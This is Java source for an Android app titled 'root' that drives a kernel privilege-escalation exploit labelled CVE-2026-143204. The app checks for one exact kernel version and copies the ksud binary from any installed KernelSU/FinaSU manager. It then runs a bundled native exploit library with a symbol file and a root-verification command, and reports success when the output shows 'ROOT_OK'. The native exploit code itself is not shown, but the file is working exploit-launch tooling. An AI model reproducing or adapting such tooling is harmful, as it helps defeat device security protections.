package com.ki123e.root;

import android.app.Activity;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.graphics.Typeface;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.TimeUnit;

public class MainActivity extends Activity {
    private static final String TARGET_RELEASE =
            "6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k";
    private static final String[] MANAGER_PACKAGES = {
            "com.sukisu.nova",
            "com.sukisu.ultra",
            "com.rifsxd.ksunext",
            "me.weishu.kernelsu",
            "com.resukisu.resukisu",
            "me.yuki.fina",
            "org.rouyashiki.yukisu"
    };
    private static final String PREFS = "root_app";
    private static final String PREF_BOOT = "success_boot";

    private final Handler ui = new Handler(Looper.getMainLooper());
    private Button runButton;
    private TextView statusView;
    private TextView logView;
    private volatile boolean running;

    private static final class Manager {
        String pkg;
        File ksud;
        boolean installed;
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(28, 28, 28, 28);
        root.setBackgroundColor(0xFFF5F7FA);

        TextView title = new TextView(this);
        title.setText("root");
        title.setTextSize(30);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setTextColor(0xFF111820);
        root.addView(title);

        TextView subtitle = new TextView(this);
        subtitle.setText("CVE-2026-143204 · 独立 FinaSU/KernelSU 提权");
        subtitle.setTextSize(13);
        subtitle.setTextColor(0xFF52606D);
        LinearLayout.LayoutParams subLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        subLp.topMargin = 4;
        root.addView(subtitle, subLp);

        TextView kernel = new TextView(this);
        kernel.setText("kernel: " + System.getProperty("os.version", "unknown"));
        kernel.setTextSize(11);
        kernel.setTextColor(0xFF52606D);
        LinearLayout.LayoutParams kl = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        kl.topMargin = 8;
        root.addView(kernel, kl);

        runButton = new Button(this);
        runButton.setText("开始 Root");
        runButton.setAllCaps(false);
        runButton.setTextSize(17);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 120);
        bl.topMargin = 18;
        root.addView(runButton, bl);
        runButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                startRoot();
            }
        });

        statusView = new TextView(this);
        statusView.setText("就绪");
        statusView.setTextSize(14);
        statusView.setTextColor(0xFF1F2933);
        LinearLayout.LayoutParams sl = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sl.topMargin = 12;
        root.addView(statusView, sl);

        ScrollView scroll = new ScrollView(this);
        LinearLayout.LayoutParams scLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f);
        scLp.topMargin = 10;
        root.addView(scroll, scLp);

        logView = new TextView(this);
        logView.setTypeface(Typeface.MONOSPACE);
        logView.setTextSize(10);
        logView.setTextColor(0xFF202124);
        logView.setTextIsSelectable(true);
        logView.setPadding(16, 16, 16, 16);
        logView.setBackgroundColor(0xFFFFFFFF);
        scroll.addView(logView);

        setContentView(root);

        if (!TARGET_RELEASE.equals(System.getProperty("os.version", ""))) {
            statusView.setText("内核版本不匹配：需要 " + TARGET_RELEASE);
            runButton.setEnabled(false);
        } else if (thisBootAlreadySucceeded()) {
            statusView.setText("本 boot 已成功执行过，请重启后再试（不要杀掉 hazard keeper）");
            runButton.setEnabled(false);
        }
    }

    private String readBootId() {
        try (BufferedReader br = new BufferedReader(new InputStreamReader(
                new FileInputStream("/proc/sys/kernel/random/boot_id"),
                StandardCharsets.UTF_8))) {
            String line = br.readLine();
            return line == null ? "" : line.trim();
        } catch (Exception e) {
            return "";
        }
    }

    private boolean thisBootAlreadySucceeded() {
        String boot = readBootId();
        if (boot.isEmpty()) return false;
        SharedPreferences sp = getSharedPreferences(PREFS, Context.MODE_PRIVATE);
        return boot.equals(sp.getString(PREF_BOOT, ""));
    }

    private void saveSuccessBoot(String boot) {
        if (boot.isEmpty()) return;
        getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit()
                .putString(PREF_BOOT, boot).apply();
    }

    private void setStatus(final String s) {
        ui.post(new Runnable() {
            @Override
            public void run() {
                statusView.setText(s);
            }
        });
    }

    private void appendLog(final String line) {
        ui.post(new Runnable() {
            @Override
            public void run() {
                logView.append(line);
                logView.append("\n");
            }
        });
    }

    private void startRoot() {
        if (running) return;
        running = true;
        runButton.setEnabled(false);
        logView.setText("");
        setStatus("准备中…");

        final String bootId = readBootId();
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    runExploit(bootId);
                } catch (Throwable t) {
                    appendLog("异常: " + t);
                    setStatus("失败: " + t.getMessage());
                    running = false;
                    ui.post(new Runnable() {
                        @Override
                        public void run() {
                            runButton.setEnabled(true);
                        }
                    });
                }
            }
        }, "root-exploit").start();
    }

    private File filesDir() {
        return getFilesDir();
    }

    private void copyAsset(String name, File dst) throws IOException {
        InputStream in = getAssets().open(name);
        FileOutputStream out = new FileOutputStream(dst);
        byte[] buf = new byte[65536];
        int n;
        try {
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        } finally {
            try { in.close(); } catch (IOException ignored) { }
            out.close();
        }
    }

    private void copyFile(File src, File dst) throws IOException {
        FileInputStream in = new FileInputStream(src);
        FileOutputStream out = new FileOutputStream(dst);
        byte[] buf = new byte[65536];
        int n;
        try {
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        } finally {
            try { in.close(); } catch (IOException ignored) { }
            out.close();
        }
        dst.setExecutable(true, true);
    }

    private boolean containsUapi(File f) {
        try (FileInputStream in = new FileInputStream(f)) {
            byte[] buf = new byte[65536];
            int n;
            int matched = 0;
            final byte[] needle = new byte[]{'u', 'a', 'p', 'i'};
            while ((n = in.read(buf)) > 0) {
                for (int i = 0; i < n; i++) {
                    if (buf[i] == needle[matched]) {
                        matched++;
                        if (matched == needle.length) return true;
                    } else {
                        matched = (buf[i] == needle[0]) ? 1 : 0;
                    }
                }
            }
        } catch (IOException ignored) { }
        return false;
    }

    private Manager findManager() {
        Manager result = new Manager();
        PackageManager pm = getPackageManager();
        for (String pkg : MANAGER_PACKAGES) {
            ApplicationInfo ai;
            try {
                ai = pm.getApplicationInfo(pkg, 0);
            } catch (PackageManager.NameNotFoundException e) {
                continue;
            } catch (Throwable t) {
                continue;
            }
            result.installed = true;
            if (ai.nativeLibraryDir == null) continue;
            File libDir = new File(ai.nativeLibraryDir);
            File direct = new File(libDir, "libksud.so");
            File chosen = null;
            if (direct.isFile() && direct.length() > (1L << 20)) {
                chosen = direct;
            } else {
                File[] files = libDir.listFiles();
                if (files != null) {
                    for (File f : files) {
                        if (f.isFile() && f.getName().endsWith(".so")
                                && f.length() > (1L << 20) && containsUapi(f)) {
                            chosen = f;
                            break;
                        }
                    }
                }
            }
            if (chosen != null) {
                File dst = new File(filesDir(), "ksud");
                try {
                    copyFile(chosen, dst);
                    result.pkg = pkg;
                    result.ksud = dst;
                    return result;
                } catch (IOException e) {
                    appendLog("复制 ksud 失败: " + e.getMessage());
                }
            }
        }
        return result;
    }

    private void runExploit(String bootId) throws Exception {
        final File dir = filesDir();
        File profile = new File(dir, "uar_profile.json");
        File ksyms = new File(dir, "ksyms_raw.txt");
        appendLog("准备 profile / ksyms …");
        copyAsset("uar_profile.json", profile);
        copyAsset("ksyms_raw.txt", ksyms);

        Manager mgr = findManager();
        if (mgr.pkg != null && mgr.ksud != null) {
            appendLog("管理器: " + mgr.pkg);
            appendLog("ksud: " + mgr.ksud.getAbsolutePath());
        } else if (mgr.installed) {
            appendLog("发现 KSU 管理器，但未找到可复制的 ksud；将交给 native 再解析");
        } else {
            appendLog("未发现 FinaSU/KernelSU 管理器，仍尝试 root shell");
        }

        File binary = new File(getApplicationInfo().nativeLibraryDir, "libuar.so");
        if (!binary.isFile()) {
            throw new IOException("missing native binary: " + binary);
        }
        appendLog("native: " + binary.getAbsolutePath());

        List<String> args = new ArrayList<>();
        args.add(binary.getAbsolutePath());
        args.add("--profile");
        args.add(profile.getAbsolutePath());
        args.add("--late-load");
        args.add("--cmd");
        args.add("id; echo ---; getenforce; echo ---; "
                + "grep '^Seccomp:' /proc/self/status; echo ---; "
                + "grep '^kernelsu ' /proc/modules");

        ProcessBuilder pb = new ProcessBuilder(args);
        pb.directory(dir);
        pb.redirectErrorStream(true);
        Map<String, String> env = pb.environment();
        env.put("UAR_KSYMS_RAW", ksyms.getAbsolutePath());
        env.put("UAR_TMPDIR", dir.getAbsolutePath());
        env.put("HOME", dir.getAbsolutePath());
        env.put("TMPDIR", dir.getAbsolutePath());
        if (mgr.pkg != null && mgr.ksud != null) {
            env.put("UAR_MANAGER", mgr.pkg);
            env.put("UAR_KSKUD_PATH", mgr.ksud.getAbsolutePath());
        }

        appendLog("启动 143204 …");
        setStatus("运行中（请保持前台）…");
        Process p;
        try {
            p = pb.start();
        } catch (IOException e) {
            appendLog("nativeLibraryDir 直接执行失败，尝试复制到 files 目录: " + e.getMessage());
            File copy = new File(dir, "uar");
            copyFile(binary, copy);
            args.set(0, copy.getAbsolutePath());
            pb = new ProcessBuilder(args);
            pb.directory(dir);
            pb.redirectErrorStream(true);
            Map<String, String> env2 = pb.environment();
            env2.put("UAR_KSYMS_RAW", ksyms.getAbsolutePath());
            env2.put("UAR_TMPDIR", dir.getAbsolutePath());
            env2.put("HOME", dir.getAbsolutePath());
            env2.put("TMPDIR", dir.getAbsolutePath());
            if (mgr.pkg != null && mgr.ksud != null) {
                env2.put("UAR_MANAGER", mgr.pkg);
                env2.put("UAR_KSKUD_PATH", mgr.ksud.getAbsolutePath());
            }
            p = pb.start();
        }

        final Process proc = p;
        final boolean[] sawRoot = new boolean[]{false};
        final boolean[] sawLate = new boolean[]{false};
        final boolean[] sawFail = new boolean[]{false};
        BufferedReader br = new BufferedReader(new InputStreamReader(
                proc.getInputStream(), StandardCharsets.UTF_8));
        String line;
        while ((line = br.readLine()) != null) {
            appendLog(line);
            if (line.contains("ROOT_OK")) sawRoot[0] = true;
            if (line.contains("LATE_LOAD_END live=1")) sawLate[0] = true;
            if (line.contains("VERIFY_FAIL")) sawFail[0] = true;
            if (line.contains("LATE_LOAD_END live=0")) {
                appendLog("（late-load 未成功）");
            }
        }
        boolean exited = proc.waitFor(420, TimeUnit.SECONDS);
        int rc = exited ? proc.exitValue() : -1;
        if (!exited) {
            appendLog("进程仍在驻留（可能已进入 root shell server 或停在保护状态）");
        } else {
            appendLog("进程退出码: " + rc);
        }
        if (sawRoot[0]) {
            saveSuccessBoot(bootId);
            if (sawLate[0]) {
                setStatus("成功：KSU/FinaSU 已加载（kernelsu Live）；重启前不要杀 hazard keeper");
            } else {
                setStatus("提权成功，但 KSU late-load 未完成；请查看日志");
            }
        } else if (sawFail[0]) {
            setStatus("失败：VERIFY_FAIL，请查看日志");
        } else {
            setStatus("未确认 root 成功，请查看日志");
        }
        running = false;
        ui.post(new Runnable() {
            @Override
            public void run() {
                if (!thisBootAlreadySucceeded()) runButton.setEnabled(true);
            }
        });
    }
}
